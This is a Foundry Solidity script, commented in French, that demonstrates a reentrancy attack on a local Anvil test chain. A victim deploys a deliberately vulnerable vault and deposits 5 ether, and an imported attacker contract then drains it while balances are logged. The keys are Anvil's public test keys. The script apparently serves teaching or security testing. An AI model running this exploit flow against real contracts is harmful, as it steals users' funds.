// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import "forge-std/Script.sol";
import "forge-std/console.sol";
import "../src/vulnerable/VulnerableVault.sol";
import "../test/exploits/ReentrancyAttacker.sol";

// Clés de test publiques d'Anvil (comptes 0 et 1). Aucune valeur réelle.
contract DemoReentrancy is Script {
    uint256 constant VICTIM_KEY = 0xac0974bec39a17e36ba4a6b4d238ff944bacb478cbed5efcae784d7bf4f2ff80;
    uint256 constant HACKER_KEY = 0x59c6995e998f97a5a0044966f0945389dc9e86dae88c7a8412f4603b6b78690d;

    function run() external {
        // 1. La victime déploie le vault et dépose 5 ether
        vm.startBroadcast(VICTIM_KEY);
        VulnerableVault vault = new VulnerableVault();
        vault.deposit{value: 5 ether}();
        vm.stopBroadcast();

        console.log("Vault vulnerable :", address(vault));
        console.log("Solde du vault AVANT attaque (wei) :", address(vault).balance);

        // 2. L'attaquant déploie son contrat et mise 1 ether
        vm.startBroadcast(HACKER_KEY);
        ReentrancyAttacker attacker = new ReentrancyAttacker(address(vault));
        attacker.attack{value: 1 ether}();
        vm.stopBroadcast();

        console.log("Solde du vault APRES attaque (wei) :", address(vault).balance);
        console.log("Solde du contrat attaquant (wei)  :", address(attacker).balance);
    }
}
